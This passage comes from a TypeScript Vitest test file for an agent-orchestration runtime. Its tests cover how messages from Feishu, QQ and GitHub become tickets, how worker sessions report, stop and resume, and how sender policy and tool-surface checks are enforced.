            logicalSessionId: logical, role: 'brain', purpose: 'decision', generation: 1, audience: 'private', at: new Date().toISOString()
        })
    expect((agentsFake.resume as ReturnType<typeof vi.fn>).mock.calls[0]![0]).toMatchObject({ resumeSessionId: handle.agentSessionId })
    expect(agents.has(handle.agentSessionId)).toBe(true)
    agentsFake.create = realCreate
})

it('resumes an existing Dialogue session with the new dialogueModel after a remount', async () => {
    const core = () => ({
        revision: 'stub-core',
        snapshot: () => ({ revision: "core-r1", personaRevision: "p1", diaryRevision: "d1", moodRevision: "m1", moodAsOf: null, audience: "owner_private" as const, diary: [], sections: [] }),
        management: { parse: () => ({ ok: false as const, code: 'NOT_A_COMMAND' }), execute: async () => ({ ok: false as const, code: 'NOT_A_COMMAND' }) }
    })
    const open = () => (runtime as unknown as { roleSessions: { open(input: Record<string, unknown>): Promise<{ agentSessionId: string }> } })
        .roleSessions.open({
            logicalSessionId: 'dialogue:restart-route', role: 'dialogue', purpose: 'chat', generation: 1, audience: 'private', at: new Date().toISOString()
        })
    runtime = await restart({ dialogueModel: { provider: 'dialogue-provider', model: 'dialogue-model-old', reasoningEffort: 'low' } })
    runtime.setCoreSource(core)
    const first = await open()
    runtime = await restart({ dialogueModel: { provider: 'dialogue-provider', model: 'dialogue-model-new', reasoningEffort: 'high' } })
    runtime.setCoreSource(core)
    const agentsFake = agents as unknown as { create: unknown; resume: ReturnType<typeof vi.fn> }
    const realCreate = agentsFake.create
    agentsFake.create = vi.fn(async () => {
        const error = new Error('session already exists')
        ;(error as { name?: string }).name = 'SessionAlreadyExistsError'
        throw error
    })
    const handle = await open()
    expect(first.agentSessionId).toBe(handle.agentSessionId)
    expect(agentsFake.resume.mock.calls[0]![0]).toMatchObject({
        resumeSessionId: handle.agentSessionId,
        agentOptions: { provider: 'dialogue-provider', model: 'dialogue-model-new', reasoningEffort: 'high' },
    })
    expect(agents.has(handle.agentSessionId)).toBe(true)
    agentsFake.create = realCreate
})

it('does not offer an old idle private QQ task as an implicit attach target for a new owner request', () => {
    const id = 'task-private-new-intent'
    const at = '2026-11-21T15:49:30.150Z'
    const trigger: Trigger = {
        id: 'qq:v1:90000:private:10001:new-task', source: 'qq', threads: [{ source: 'qq', id: '10001' }],
        actor: { source: 'qq', id: '10001' }, human: true, addressed: 'direct', at, text: 'new private task',
        channel: { source: 'qq', thread: '10001', address: { kind: 'private', conversation_id: '10001' } },
        meta: { reply_to: null }
    }
    runtime.store.triggers.save(trigger)
    runtime.store.tickets.save({
        id, title: 'Old open task', decisionId: 'decision-old',
        mandate: { strength: 'explicit', policyVersion: 'p1', basis: { via: 'addressed', addressed: 'direct' },
            actor: { source: 'qq', id: '10001' }, scope: 'qq:private:10001' },
        channels: [trigger.channel!], assignments: [{ id: 'assignment-old', state: 'running', createdAt: at, startedAt: at, mode: 'direct' }],
        inputs: [], undelivered: [], createdAt: at, updatedAt: at, origin: { triggerId: trigger.id, triggerIds: [trigger.id] },
        taskBudget: { dispatches: 2, toolMs: 4 }, ledgerRevision: 3,
    })
    runtime.setChannelPolicySource(() => ({ owner_ids: ['10001'], allowed_groups: ['20001'] }))
    const internal = runtime as unknown as { attachTargetFor(trigger: Trigger): string | undefined }
    expect(internal.attachTargetFor(trigger)).toBeUndefined()
    const trace = runtime.store.keys('myfish:router:trace:').map(key => runtime.store.get<Record<string, unknown>>(key))
        .find(item => item?.kind === 'attach-target-private-new-intent' && item.triggerId === trigger.id)
    expect(trace).toMatchObject({ kind: 'attach-target-private-new-intent', triggerId: trigger.id, candidateCount: 1 })
})

it('closes the local direct-send tool surface for both roles — R2 关闭旧直发旁路（§8.2/UT18）', async () => {
    const { sessionId } = await acceptedTicket()
    expectLegacyReplyToolsAbsent(runtime.masterId, sessionId)
    expect(ALLOWED_LOCAL_TOOLS).not.toContain('orchestrator_reply')
    expect(ALLOWED_LOCAL_TOOLS).not.toContain('orchestrator_ack')
    expect(() => assertLocalToolSurface([...ALLOWED_LOCAL_TOOLS, 'orchestrator_reply'])).toThrow('Unexpected local tool surface')
    expect(() => assertLocalToolSurface([...ALLOWED_LOCAL_TOOLS, 'orchestrator_ack'])).toThrow('Unexpected local tool surface')
    expect(() => assertLocalToolSurface([...ALLOWED_LOCAL_TOOLS, 'send_reply'])).toThrow('Unexpected local tool surface')
    expect(() => assertLocalToolSurface([...ALLOWED_LOCAL_TOOLS, 'unreviewed_local_tool'])).toThrow('Unexpected local tool surface')
})

it('relays an explicit member mention as a candidate and creates the ticket, acknowledgement, subscription and worker on accept', async () => {
    const { trigger, ticket, sessionId } = await acceptedTicket()
    const candidate = relays(runtime.masterId).find(item => item.kind === 'candidate')!
    expect(candidate).toMatchObject({ strength: 'explicit', trigger_id: trigger.id, next_action: 'Route it with orchestrator_route as dispatch says: accept, attach, stop or ignore.' })
    expect(ticket).toMatchObject({
        title: '修复回归', mandate: { strength: 'explicit', basis: expect.objectContaining({ via: 'addressed', source: 'feishu', sender: 'Alice', addressed: 'mention', scope: expect.objectContaining({ chatId: CHAT }) }) },
        execution: expect.objectContaining({ name: expect.stringMatching(/^fix-regression-/) }), origin: expect.objectContaining({ triggerId: trigger.id })
    })
    expect(ticket).not.toHaveProperty('ended')
    // The ticket's execution environment is fixed at accept time: its directory under the execution root, and the Sources' values from its Trigger.
    expect(ticket.execution!.directory).toBe(join(directory, 'work', ticket.execution!.name))
    expect(Object.fromEntries(runtime.ticketEnvironment(ticket).map(variable => [variable.key, variable.value]))).toMatchObject({ DSH_SUPERAGENT_DIR: ticket.execution!.directory, DSH_SUPERAGENT_NAME: ticket.execution!.name, DSH_SUPERAGENT_TICKET: ticket.id, DSH_SUPERAGENT_FEISHU_CHAT: CHAT, DSH_SUPERAGENT_GITHUB_REPOSITORY: 'acme/widgets', DSH_SUPERAGENT_GITHUB_ACCOUNT: 'agent-bot', DSH_SUPERAGENT_GITHUB_NUMBER: '' })
    expect(ticket.assignments).toEqual([expect.objectContaining({ state: 'running', startedAt: expect.any(String) })])
    expect(sessionId).toBe(currentWorkerSessionId(ticket))
    expect(runtime.store.threads.get(`feishu:${CHAT}:om_1`)?.subscriptions).toEqual([ticket.id])
    // R2 §8.2: the accept composes no ack; the Dialogue role would. The internal reply path still delivers through the Outbox.
    expect(runtime.store.replyStatus(key('ack', trigger.id))).toBeUndefined()
    runtime.engine.reply({ purpose: 'acknowledgement', ticketId: ticket.id, triggerId: trigger.id, text: '收到，修复回归。' })
    await runtime.sendReplies()
    expect(runtime.store.replyStatus(key('ack', trigger.id))).toBe('sent')
    const larkCalls = vi.mocked(Commands.prototype.lark).mock.calls.map(([args]) => args)
    expect(larkCalls.find(args => args[1] === '+messages-reply')).toEqual(expect.arrayContaining(['--message-id', 'om_1', '--markdown', '收到，修复回归。']))
    // The first message holds the request itself: an explicit ticket has no assignment text beyond it, and nothing to read first.
    const first = relays(sessionId)[0]!
    expect(first).toEqual({
        ticket_id: ticket.id, title: '修复回归', trigger: expect.objectContaining({
            trigger_id: trigger.id, from: MEMBER,
            thread: `feishu:${CHAT}:om_1`, text: trigger.text
        })
    })
    expect(first.trigger).not.toHaveProperty('read')
    expect(await route({ kind: 'accept', trigger_id: trigger.id, title: 'again', worktree_name: worktreeName })).toMatchObject({ ticket: { ticket_id: ticket.id } })
})

it('fans a person\'s later thread message out to the live worker as context and tells the orchestrator, without an Eval', async () => {
    const { ticket, sessionId } = await acceptedTicket()
    deliveries.mockClear()
    const followup = feishu('2', '顺便看看日志', { mentions: [], root_id: 'om_1', sender_id: 'ou_guest' })
    await receive(followup)
    const worker = relays(sessionId)
    expect(worker).toHaveLength(1)
    expect(worker[0]).toMatchObject({ trigger_id: followup.id, from: 'ou_guest', text: '顺便看看日志' })
    expect(worker[0]).not.toHaveProperty('read')
    // Its resource renders the same, from the ticket; no body of it is stored.
    const resource = `ticket/${ticket.id}/input/${key(runtime.store.tickets.get(ticket.id)!.inputs[0]!.id)}`
    expect(JSON.parse(((await runTool(sessionId, 'orchestrator_read', { resource })) as { text: string }).text)).toEqual(worker[0])
    expect(runtime.store.get(resource)).toBeUndefined()
    expect(runtime.store.tickets.get(ticket.id)!.inputs).toEqual([expect.objectContaining({ kind: 'trigger', triggerId: followup.id })])
    expect(relays(runtime.masterId)).toEqual([{
        kind: 'follow_up', trigger_id: followup.id, from: 'ou_guest', thread: `feishu:${CHAT}:om_1`,
        at: followup.at, text: '顺便看看日志', delivered_to: [{ ticket_id: ticket.id, title: '修复回归', state: 'working' }],
        note: expect.stringContaining('worker has it and decides')
    }])
    expect(runtime.store.decisions.byThread(`feishu:${CHAT}:om_1`).map(decision => decision.triggerIds)).toEqual([[ticket.origin.triggerId]])
    expect(await runTool(sessionId, 'orchestrator_read', { resource: `trigger/${followup.id}` }))
        .toMatchObject({ trigger_id: followup.id, around: { before: expect.objectContaining({ read: `trigger/${key('feishu', 'om_1')}` }) } })
})

it('assesses a proactive observation in the orchestrator Session and creates the ticket only on a positive auto-mode decision', async () => {
    const observe = (mode: 'observe' | 'auto') => runtime.settings.save('eval', { ...runtime.store.settings().eval, mode }, runtime.store.blockRevision('eval'), 'panel')
    await observe('observe')
    const trigger = feishu('3', '这个文案好奇怪，改成“浏览网页”吧', { mentions: [] })
    await receive(trigger)
    const candidate = relays(runtime.masterId).at(-1)!
    expect(candidate).toMatchObject({ kind: 'candidate', strength: 'inferred', mode: 'observe', next_action: expect.stringContaining('orchestrator_eval') })
    vi.spyOn(Commands.prototype, 'lark').mockResolvedValue({ items: [{ message_id: 'om_3', chat_id: CHAT }] })
    const details = await runTool(runtime.masterId, 'orchestrator_eval', { trigger_id: trigger.id })
    // The rules are in the main Session's Policy section; the context names the Policy version it was built from.
    expect(details).not.toHaveProperty('rules')
    expect(details).toMatchObject({ trigger_id: trigger.id, strength: 'inferred', policy_version: policyVersion(runtime.store.settings()), thread: expect.objectContaining({ complete: true, loaded_messages: 0 }) })
    const decision = (id: string) => ({
        trigger_id: id, decision: 'accept', title: '文案修订', worktree_name: 'copy-fix', scope: '改副标题', reason: 'explicit copy change', intent_evidence: 'quoted',
        rule_assessments: [{ rule_id: 'copy', matched: true, reason: 'copy change' }, { rule_id: 'visual', matched: false, reason: 'not visual' }],
        direction: { implementation_requested: true, target_basis: 'specified', requires_design_decision: false, evidence: 'the message names the replacement' }
    })
    expect(await runTool(runtime.masterId, 'orchestrator_eval_decide', decision(trigger.id))).toMatchObject({ decision: 'ignore', reason: expect.stringContaining('Observe mode') })
    expect(runtime.store.tickets.list()).toEqual([])
    expect(runtime.store.decisions.byThread(`feishu:${CHAT}:om_3`)[0]!.audit).toMatchObject({ would_accept: true, proposal: { title: '文案修订' } })
    await observe('auto')
    const again = feishu('5', '把副标题改成“浏览网页”', { mentions: [] })
    await receive(again)
    await runTool(runtime.masterId, 'orchestrator_eval', { trigger_id: again.id })
    const accepted = await runTool(runtime.masterId, 'orchestrator_eval_decide', decision(again.id))
    expect(accepted).toMatchObject({ decision: 'accept', ticket: { ticket_id: expect.any(String) } })
    const ticket = runtime.store.tickets.get((accepted.ticket as { ticket_id: string }).ticket_id)!
    expect(ticket.mandate).toMatchObject({ strength: 'inferred', basis: expect.objectContaining({ via: 'admission', rules: ['copy'], observation: { mode: 'auto' } }) })
    // No mechanical ack: Dialogue owns natural expression (R2 §8.2).
    expect(runtime.store.replyStatus(key('ack', again.id))).toBeUndefined()
    expect(await runTool(currentWorkerSessionId(ticket)!, 'orchestrator_read', { resource: `ticket/${ticket.id}/assignment` })).toMatchObject({ text: expect.stringContaining('Proactively accepted under copy') })
})

it('accepts silently under a rule that says so, gives the worker the rule procedure, and closes it as dropped when nothing is left for a human — R2 关闭旧直发旁路（§8.2/UT18）', async () => {
    const policy = runtime.store.settings().policy
    await runtime.settings.save('policy', { ...policy, rules: [...policy.rules, { id: 'silent-bugfix', name: '沉默地复现和修复', enabled: true, instruction: 'Reproduce minimally first; accept silently.' }] }, runtime.store.blockRevision('policy'), 'panel')
    await runtime.settings.save('eval', { ...runtime.store.settings().eval, mode: 'auto' }, runtime.store.blockRevision('eval'), 'panel')
    const trigger = feishu('20', '切换主题后刷新，图标颜色不对', { mentions: [] })
    await receive(trigger)
    vi.spyOn(Commands.prototype, 'lark').mockResolvedValue({ items: [{ message_id: 'om_20', chat_id: CHAT }] })
    await runTool(runtime.masterId, 'orchestrator_eval', { trigger_id: trigger.id })
    const accepted = await runTool(runtime.masterId, 'orchestrator_eval_decide', {
        trigger_id: trigger.id, decision: 'accept', title: '主题图标颜色', worktree_name: 'theme-icon-color', scope: 'bug', reason: 'reported defect', intent_evidence: 'quoted',
        rule_assessments: [{ rule_id: 'copy', matched: false, reason: 'no' }, { rule_id: 'visual', matched: false, reason: 'no' }, { rule_id: 'silent-bugfix', matched: true, reason: 'bug report' }],
        direction: { implementation_requested: true, target_basis: 'existing-standard', requires_design_decision: false, evidence: 'expected colour is the light palette' }
    })
    const ticket = runtime.store.tickets.get((accepted.ticket as { ticket_id: string }).ticket_id)!
    expectLegacyReplyToolsAbsent(runtime.masterId, currentWorkerSessionId(ticket)!)
    expect(runtime.store.replyStatus(key('ack', trigger.id))).toBeUndefined()
    await runtime.idle()
    expect(sections.get(currentWorkerSessionId(ticket)!)!.text({})).toContain(mandateInstructions({ strength: 'inferred' }))
    expect(await runTool(currentWorkerSessionId(ticket)!, 'orchestrator_read', { resource: `ticket/${ticket.id}/assignment` })).toMatchObject({ text: expect.stringContaining('沉默地复现和修复 (silent-bugfix): Reproduce minimally first; accept silently.') })
    expect(() => runtime.engine.reply({ ticketId: ticket.id, purpose: 'result', text: 'x' })).toThrow('not ready')
    await runTool(currentWorkerSessionId(ticket)!, 'orchestrator_report', { state: 'blocked', summary: 'needs a decision' })
    expect(() => runtime.engine.reply({ ticketId: ticket.id, purpose: 'result', text: 'x' })).toThrow('not ready')
    // Nothing left for a human: the ticket closes instead of waiting, and the rule's closing sentence can still be delivered.
    await runTool(currentWorkerSessionId(ticket)!, 'orchestrator_report', { state: 'dropped', summary: 'too complex; recorded in #123' })
    expect(runtime.store.tickets.get(ticket.id)).toMatchObject({ ended: expect.objectContaining({ by: 'executor', outcome: 'dropped' }) })
    expect(await engineReply({ ticketId: ticket.id, purpose: 'result', text: '看到这个问题我试了一下，能复现，修复需要较大改动，已记在 #123。' })).toMatchObject({ status: 'sent' })
})

it('records worker reports, binds the task PR, ends the ticket on ready without a PR, and relays attention — R2 关闭旧直发旁路（§8.2/UT18）', async () => {
    // B04: the terminal notice is Dialogue-composed, so the role's snapshot source must be available.
    runtime.setCoreSource(() => ({ revision: 'core-r1', snapshot: () => ({ revision: 'core-r1', personaRevision: 'p1', diaryRevision: 'd1', moodRevision: 'm1', moodAsOf: null as string | null, audience: 'owner_private' as const, diary: [] as { entry_id: string; at: string; text: string }[], sections: [] }), management: { parse: () => ({ ok: false as const, code: 'NOT_A_COMMAND' }), execute: async () => ({ ok: false as const, code: 'NOT_A_COMMAND' }) } }))
    const { ticket, sessionId } = await acceptedTicket()
    expectLegacyReplyToolsAbsent(runtime.masterId, sessionId)
    deliveries.mockClear()
    expect(await runTool(sessionId, 'orchestrator_report', { state: 'progress', summary: 'started' })).toMatchObject({ notification: 'internal_only' })
    expect(relays(runtime.masterId)).toEqual([])
    await runTool(sessionId, 'orchestrator_report', { state: 'progress', summary: 'need a decision', human_action: 'Desktop too?' })
    expect(runtime.store.tickets.get(ticket.id)!.attention).toMatchObject({ question: 'Desktop too?' })
    expect(relays(runtime.masterId).at(-1)).toMatchObject({ kind: 'worker_attention', ticket: { ticket_id: ticket.id, attention: { question: 'Desktop too?' } } })
    expect(() => runtime.engine.reply({ ticketId: ticket.id, purpose: 'attention', question: 'other', text: 'x' })).toThrow('current attention question')
    expect(await engineReply({ ticketId: ticket.id, purpose: 'attention', question: 'Desktop too?', text: '要不要也改桌面端？' })).toMatchObject({ status: 'sent' })
    await runTool(sessionId, 'orchestrator_report', { state: 'progress', summary: 'pr open', pr_number: 42, human_action: null })
    const bound = runtime.store.tickets.get(ticket.id)!
    expect(pullOf(bound)).toBe(42)
    expect(bound.attention).toBeUndefined()
    expect(runtime.store.threads.get('github:42')?.subscriptions).toEqual([ticket.id])
    await runTool(sessionId, 'orchestrator_report', { state: 'ready', summary: 'reviewed' })
    expect(runtime.store.tickets.get(ticket.id)!.ended).toBeUndefined()
    expect(relays(runtime.masterId).at(-1)).toMatchObject({ kind: 'worker_report', state: 'ready' })
    expect(await engineReply({ ticketId: ticket.id, purpose: 'result', text: '已提交 PR #42，待 review。' })).toMatchObject({ status: 'sent' })
    const mergedAt = new Date().toISOString()
    const merged = {
        number: 42, state: 'closed', merged: true, merged_at: mergedAt, html_url: 'https://github.com/acme/widgets/pull/42',
        user: { login: 'agent-bot' }, head: { sha: 'abc', ref: 'agent/x', repo: { full_name: 'acme/widgets' } }
    }
    await observePull(runtime.context(githubKind), merged)
    const ended = runtime.store.tickets.get(ticket.id)!
    expect(ended).toMatchObject({ ended: expect.objectContaining({ by: 'executor', outcome: 'merged' }) })
    // The ended ticket keeps its Subscription to the PR, so a later human comment there resumes it.
    expect(runtime.store.threads.get('github:42')?.subscriptions).toEqual([ticket.id])
    // Its worker's last word was its ready report, so its turn is not cancelled: it ends it itself.
    expect(agents.get(sessionId)!.cancel).not.toHaveBeenCalled()
    // B04 contract change: the terminal notice is composed by the Dialogue role (its mechanical text is
    // only the mouth-failure fallback), so the receipt lands after the role's turn instead of inline.
    await vi.waitFor(() => expect(runtime.store.replyStatus(key('pr-terminal', '42', 'feishu', JSON.stringify({ chatId: CHAT, messageId: 'om_1' }), 'merged'))).toBeDefined())
})

it('lists each ticket with the Threads it subscribes to, as their Sources describe them', async () => {
    const { sessionId, ticket } = await acceptedTicket()
    await runTool(sessionId, 'orchestrator_report', { state: 'progress', summary: 'pr open', pr_number: 42 })
    const line = () => ticketList(viewsOf(runtime), 'working', 0, 20).items.find(item => item.id === ticket.id)!
    runtime.store.threads.describe('github:42', { label: '#42 Fix the margin', facts: { number: { value: '#42' }, ci: { label: 'CI', value: { zh: '通过', en: 'passed' } } } })
    expect(line()).not.toHaveProperty('prNumber')
    expect(line().threads).toContainEqual(expect.objectContaining({ key: 'github:42', source: 'github', title: '#42 Fix the margin', facts: { number: { value: '#42' }, ci: { label: 'CI', value: { zh: '通过', en: 'passed' } } } }))
    runtime.store.threads.describe('github:42', { facts: { ci: null } })
    expect(line().threads.find(thread => thread.key === 'github:42')!.facts).toEqual({ number: { value: '#42' } })
})

it('shows a message that carries JSON, with or without a label, as its label and values on lines', () => {
    const text = `GitHub PR #7 CI: ${JSON.stringify({ head: 'abc1234', checks: [{ name: 'e2e', status: 'completed', conclusion: 'failure' }, { name: 'lint', status: 'in_progress', conclusion: null }], statuses: [] })}`
    expect(readable(text)).toBe('GitHub PR #7 CI\nhead: abc1234\nchecks:\n- e2e · completed · failure\n- lint · in_progress\nstatuses: ')
    expect(preview(text)).toBe('GitHub PR #7 CI head: abc1234 checks: e2e · completed · failure lint · in_progress statuses:')
    expect(readable('see {this} later')).toBe('see {this} later')
    expect(readable('label: {not json}')).toBe('label: {not json}')
})

it('ends a ticket on ready when no PR is bound', async () => {
    const { ticket, sessionId } = await acceptedTicket()
    await runTool(sessionId, 'orchestrator_report', { state: 'ready', summary: 'done locally' })
    expect(runtime.store.tickets.get(ticket.id)).toMatchObject({ ended: expect.objectContaining({ outcome: 'completed' }) })
    await expect(runTool(sessionId, 'orchestrator_report', { state: 'progress', summary: 'late' })).rejects.toThrow('Ticket ended')
})

it('stops a ticket on a person\'s instruction for good, and resumes an ended one on any person\'s message on its thread', async () => {
    const { ticket, sessionId } = await acceptedTicket()
    const request = feishu('5', '@bot 停下，不用修了', { root_id: 'om_1' })
    await receive(request)
    expect(await route({ kind: 'stop', ticket_id: ticket.id, trigger_id: request.id }))
        .toMatchObject({ decision: 'stop', reason: 'Human asked to stop', ticket: { ticket_id: ticket.id, state: 'stopped' } })
    // The end says it was a person's stop once: no reason that repeats the outcome, none copied onto the Assignment.
    const stopped = runtime.store.tickets.get(ticket.id)!
    expect(stopped.ended).toEqual({ at: expect.any(String), by: 'human', outcome: 'stopped' })
    expect(stopped.assignments[0]).not.toHaveProperty('endedReason')
    expect(agents.get(sessionId)!.cancel).toHaveBeenCalledWith({ kind: 'user' }, { keepInbox: false })
    // A stop withdraws the mandate: later messages wait as context, and only new work restarts it.
    const guest = feishu('6', '继续吧', { mentions: [], root_id: 'om_1', sender_id: 'ou_guest' })
    await receive(guest)
    await runtime.pump()
    expect(runtime.store.tickets.get(ticket.id)!.ended).toBeDefined()
    // B01: the stopped ticket is not a resumable attach target (a human stop keeps it stopped), so the
    // Router refuses the attach before the Engine runs; the Engine's own 'stopped' refusal still governs
    // any attach the Router resolves (e.g. an ended non-human ticket).
    await expect(route({ kind: 'attach', ticket_id: ticket.id, trigger_id: guest.id }))
        .rejects.toThrow(/Attach needs the Router-resolved exact ticket/)
    // A ticket that ended by itself resumes on a person's message on its thread, whoever sent it.
    const other = await acceptedTicket(feishu('20', '@bot 修另一个'))
    await runTool(other.sessionId, 'orchestrator_report', { state: 'dropped', summary: 'not reproduced' })
    expect(runtime.store.tickets.get(other.ticket.id)!.ended).toBeDefined()
    await receive(feishu('21', '我这边还能复现', { mentions: [], root_id: 'om_20', sender_id: 'ou_guest' }))
    await runtime.pump()
    const resumed = runtime.store.tickets.get(other.ticket.id)!
    expect(resumed.ended).toBeUndefined()
    expect(resumed.assignments).toHaveLength(2)
    expect(resumed.inputs.map(input => input.kind)).toContain('resumed')
})

it('tells live workers about policy changes instead of revoking them and restarts in-flight assessments', async () => {
    const { ticket, sessionId } = await acceptedTicket()
    const pending = feishu('8', '新观察', { mentions: [], sender_id: MEMBER, root_id: undefined })
    await receive(pending)
    expect(runtime.store.threads.get(`feishu:${CHAT}:om_8`)?.evaluating).toBeDefined()
    deliveries.mockClear()
    const settings = runtime.store.settings()
    const result = await runtime.settings.save('policy', { ...settings.policy, rules: settings.policy.rules.map(rule => ({ ...rule, enabled: rule.id === 'copy' })) }, runtime.store.blockRevision('policy'), 'panel')
    await runtime.idle()
    expect(result).toMatchObject({ saved: true, policy_changed: true })
    // The rules changed, but not as they bear on this explicit ticket, whose requester is still allowed: its worker is not woken.
    expect(runtime.store.tickets.get(ticket.id)!.inputs).toEqual([])
    expect(relays(sessionId)).toEqual([])
    // Its requester comes off the allowed list: the worker is told so, inline, and the ticket goes on.
    const current = runtime.store.settings().policy
    await runtime.settings.save('policy', { ...current, sources: { ...current.sources, feishu: { ...current.sources.feishu!, allowed: [] } } },
        runtime.store.blockRevision('policy'), 'panel')
    await runtime.idle()
    expect(runtime.store.tickets.get(ticket.id)!.inputs).toEqual([expect.objectContaining({
        kind: 'policy-changed',
        effect: { requesterAllowed: false, requester: { source: 'feishu', id: MEMBER } }
    })])
    expect(runtime.store.tickets.get(ticket.id)!.ended).toBeUndefined()
    expect(relays(sessionId)).toEqual([{ text: expect.stringContaining('may no longer start work') }])
    expect(runtime.store.decisions.byThread(`feishu:${CHAT}:om_8`)[0]).toMatchObject({ kind: 'unavailable', reason: [{ code: 'policyChanged' }] })
    expect(relays(runtime.masterId).filter(item => item.kind === 'candidate' && item.trigger_id === pending.id)).toHaveLength(1)
})

it('attaches an event to an existing open task through orchestrator_route', async () => {
    const { ticket, sessionId } = await acceptedTicket()
    const other = feishu('9', '@bot 顺手把这里也改了', { root_id: undefined })
    await receive(other)
    deliveries.mockClear()
    expect(await route({ kind: 'attach', ticket_id: ticket.id, trigger_id: other.id, note: '同一个页面' })).toMatchObject({ ticket: { ticket_id: ticket.id } })
    expect(runtime.store.threads.get(`feishu:${CHAT}:om_9`)?.subscriptions).toEqual([ticket.id])
    expect(runtime.store.decisions.byThread(`feishu:${CHAT}:om_9`)).toEqual([expect.objectContaining({ kind: 'ignore', reason: [{ code: 'routed', values: { ticket: ticket.id } }] })])
    expect(relays(sessionId)[0]).toMatchObject({ trigger_id: other.id, text: '@bot 顺手把这里也改了', routing_note: '同一个页面' })
})

it('acknowledges a follow-up from the worker once and rejects events outside the task — R2 关闭旧直发旁路（§8.2/UT18）', async () => {
    const { sessionId, ticket } = await acceptedTicket()
    expectLegacyReplyToolsAbsent(runtime.masterId, sessionId)
    const followup = feishu('10', '还有这个', { mentions: [], root_id: 'om_1' })
    await receive(followup)
    expect(await engineReply({ purpose: 'acknowledgement', ticketId: ticket.id, triggerId: followup.id, text: '收到，也处理这个。' }))
        .toMatchObject({ status: 'sent', reused: false })
    expect(await engineReply({ purpose: 'acknowledgement', ticketId: ticket.id, triggerId: followup.id, text: '不同措辞' })).toMatchObject({ reused: true })
    const stranger = feishu('11', '无关', { mentions: [], root_id: undefined })
    await receive(stranger)
    expect(() => runtime.engine.reply({ purpose: 'acknowledgement', ticketId: ticket.id, triggerId: stranger.id, text: 'x' })).toThrow('does not belong')
    expect(runtime.store.tickets.get(ticket.id)!.inputs.map(input => input.kind)).toEqual(['trigger'])
})

it('treats GitHub comments through the same gate: mentions by members are explicit, others need an existing task', async () => {
    const stranger = commentTrigger({ id: 1, body: 'looks wrong', user: { login: 'someone' }, html_url: 'https://github.com/acme/widgets/pull/7#issuecomment-1', created_at: '2026-09-09T00:00:00Z' }, { number: 7, isPr: true }, 'conversation', 'agent-bot')
    await receive(stranger)
    expect(runtime.store.decisions.byThread('github:7')).toEqual([expect.objectContaining({ kind: 'ignore', reason: [expect.objectContaining({ code: 'not_a_member' })] })])
    const mention = commentTrigger({ id: 2, body: '@agent-bot please fix', user: { login: 'alice' }, html_url: 'https://github.com/acme/widgets/pull/7#issuecomment-2', created_at: '2026-09-09T00:01:00Z' }, { number: 7, isPr: true }, 'conversation', 'agent-bot')
    await receive(mention)
    expect(relays(runtime.masterId).at(-1)).toMatchObject({ kind: 'candidate', strength: 'explicit', trigger_id: mention.id })
    const result = await route({ kind: 'accept', trigger_id: mention.id, title: 'Fix PR 7', worktree_name: 'fix-pr' })
    const ticket = runtime.store.tickets.get((result.ticket as { ticket_id: string }).ticket_id)!
    expect(ticket.channels).toEqual([expect.objectContaining({ source: 'github', address: expect.objectContaining({ number: '7' }) })])
    // The PR's head is a variable of the ticket's execution environment; a prepare command may fetch it.
    expect(Object.fromEntries(runtime.ticketEnvironment(ticket).map(variable => [variable.key, variable.value]))).toMatchObject({ DSH_SUPERAGENT_GITHUB_NUMBER: '7', DSH_SUPERAGENT_GITHUB_PR_HEAD: 'refs/pull/7/head', DSH_SUPERAGENT_FEISHU_CHAT: '' })
    const ci = { ...stranger, id: 'ci-1', human: false, text: 'GitHub PR #7 CI: failing', meta: { ci: true } }
    await receive(ci)
    expect(runtime.store.tickets.get(ticket.id)!.inputs).toEqual([expect.objectContaining({ triggerId: 'ci-1' })])
})

it('relays an allowed sender\'s mention in a new Issue as an explicit candidate from the poll that reads its notification', async () => {
    const issue = {
        id: 1012, number: 12, title: 'Login fails', body: '@agent-bot please fix the login', state: 'open',
        created_at: '2026-09-09T00:00:00Z', html_url: 'https://github.com/acme/widgets/issues/12', user: { login: 'alice', type: 'User' }
    }
    const notification = {
        id: 'n1', updated_at: issue.created_at, reason: 'mention', repository: { full_name: 'acme/widgets' },
        subject: { url: 'https://api.github.com/repos/acme/widgets/issues/12', type: 'Issue', title: issue.title }
    }
    vi.spyOn(Commands.prototype, 'run').mockResolvedValue(`HTTP/2.0 200 OK\r\nX-Poll-Interval: 60\r\n\r\n${JSON.stringify([notification])}`)
    vi.spyOn(Commands.prototype, 'gh').mockResolvedValue(issue)
    vi.spyOn(Commands.prototype, 'pages').mockResolvedValue([])
    runtime.store.set('github-since', '2026-09-08T23:59:00.000Z')
    await pollRound(runtime.context(githubKind))
    await runtime.idle()
    const candidate = relays(runtime.masterId).at(-1)
    expect(candidate).toMatchObject({ kind: 'candidate', strength: 'explicit', trigger_id: key('github-issue', '12'), thread: 'github:12' })
})

it('ignores an allowed sender\'s new Issue that does not mention the agent, and an unlisted sender\'s mention, from the poll that reads them', async () => {
    const poll = async (number: number, body: string, login: string) => {
        const issue = { id: 1000 + number, number, title: 'Login fails', body, state: 'open', created_at: '2026-09-09T00:00:00Z', html_url: `https://github.com/acme/widgets/issues/${number}`, user: { login, type: 'User' } }
        const notification = {
            id: `n${number}`, updated_at: issue.created_at, reason: 'subscribed', repository: { full_name: 'acme/widgets' },
            subject: { url: `https://api.github.com/repos/acme/widgets/issues/${number}`, type: 'Issue', title: issue.title }
        }
        vi.spyOn(Commands.prototype, 'run').mockResolvedValue(`HTTP/2.0 200 OK\r\nX-Poll-Interval: 60\r\n\r\n${JSON.stringify([notification])}`)
        vi.spyOn(Commands.prototype, 'gh').mockResolvedValue(issue)
        vi.spyOn(Commands.prototype, 'pages').mockResolvedValue([])
        runtime.store.set('github-since', '2026-09-08T23:59:00.000Z')
        await pollRound(runtime.context(githubKind))
        await runtime.idle()
        await runtime.idle()
        return key('github-issue', String(number))
    }
    const quiet = await poll(12, 'The login page fails after the update', 'alice')
    expect(runtime.store.decisions.byThread('github:12')).toEqual([expect.objectContaining({ kind: 'ignore', reason: [{ code: 'no_mention', triggerId: quiet }] })])
    const stranger = await poll(13, '@agent-bot please fix the login', 'mallory')
    expect(runtime.store.decisions.byThread('github:13')).toEqual([expect.objectContaining({ kind: 'ignore', reason: [{ code: 'not_a_member', triggerId: stranger }] })])
    expect(relays(runtime.masterId).filter(item => item.kind === 'candidate')).toEqual([])
})

it('keeps Issue Triggers stored before Issues arrived through notifications readable on their Thread', async () => {
    const stored: Trigger = {
        id: key('github-issue', '5'), source: 'github-issue', threads: [{ source: 'github', id: '5' }],
        actor: { source: 'github', id: 'alice' }, human: true, at: '2026-09-01T00:00:00Z', text: 'Bug\n\ndetails',
